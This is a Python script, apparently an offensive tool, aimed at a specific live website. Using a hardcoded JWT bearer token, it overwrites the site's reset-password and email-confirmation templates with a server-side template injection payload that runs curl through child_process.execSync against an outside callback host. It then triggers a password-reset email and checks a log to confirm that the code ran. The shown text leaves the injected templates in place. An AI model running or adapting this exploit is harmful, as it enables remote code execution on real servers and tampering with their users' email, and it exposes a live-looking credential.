import json, urllib.request, urllib.error, time, os, re, subprocess, random, string
BASE='https://nkbangladesh.co.bd'
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwiaWF0IjoxNzk2MTgyMzQ1LCJleHAiOjE3OTg3NzQzNDV9.4odKyiHZhRTEeYRRG3EtF3CYDq2O0HBPPlT0VGM0QS8'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
def req(path, method='GET', body=None, timeout=30, auth=True):
    data=None; h={'User-Agent':UA}
    if auth: h['Authorization']='Bearer '+JWT
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        resp=urllib.request.urlopen(r,timeout=timeout)
        return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e)

def grep_log(tag):
    try:
        out=subprocess.run("grep -a '%s' /var/log/nginx/access.log | tail -5"%tag, shell=True, capture_output=True, text=True, timeout=20)
        return out.stdout.strip()
    except Exception as e:
        return 'GREP_ERR '+repr(e)

# phase 1 payload: callback marker via execSync curl
P1="<%try{process.getBuiltinModule('child_process').execSync(\"curl -s -m 8 'https://attendance.ava.co.bd/media-bucket/attendance/ssti14647a'\")}catch(e){try{process.mainModule.require('child_process').execSync(\"curl -s -m 8 'https://attendance.ava.co.bd/media-bucket/attendance/ssti14647b'\")}catch(x){}}%>"

st, body = req('/users-permissions/email-templates')
print('GET_TPL', st, 'len', len(body))
try:
    tpl=json.loads(body); orig=json.dumps(tpl,ensure_ascii=False)
    open('/tmp/i14647_orig.json','w').write(orig)
    print('TPL_KEYS', list(tpl.keys()))
except Exception as e:
    print('TPL_PARSE_ERR', repr(e)); orig=None; tpl=None

rand=''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(6))
email='i14647'+rand+'@example.com'; pw='Str0ng!14647'
st, body = req('/api/auth/local/register','POST',{'username':'i14647'+rand,'email':email,'password':pw}, auth=False)
print('REGISTER', st, body[:300])

if tpl is not None:
    mod=json.loads(orig)
    for k in ('reset_password','email_confirmation'):
        if k in mod and 'options' in mod[k]:
            mod[k]['options']['message']=P1
    st, body = req('/users-permissions/email-templates','PUT',mod)
    print('PUT_TPL', st, body[:200])
    st2, b2 = req('/users-permissions/email-templates')
    print('VERIFY_STORED', st2, ('ssti14647a' in b2))

st, body = req('/api/auth/forgot-password','POST',{'email':email}, auth=False)
print('FORGOT', st, body[:300])
time.sleep(4)
hit=grep_log('ssti14647')
print('LOG_HIT_PHASE1:', hit if hit else 'NONE')
print('PHASE1_DONE')
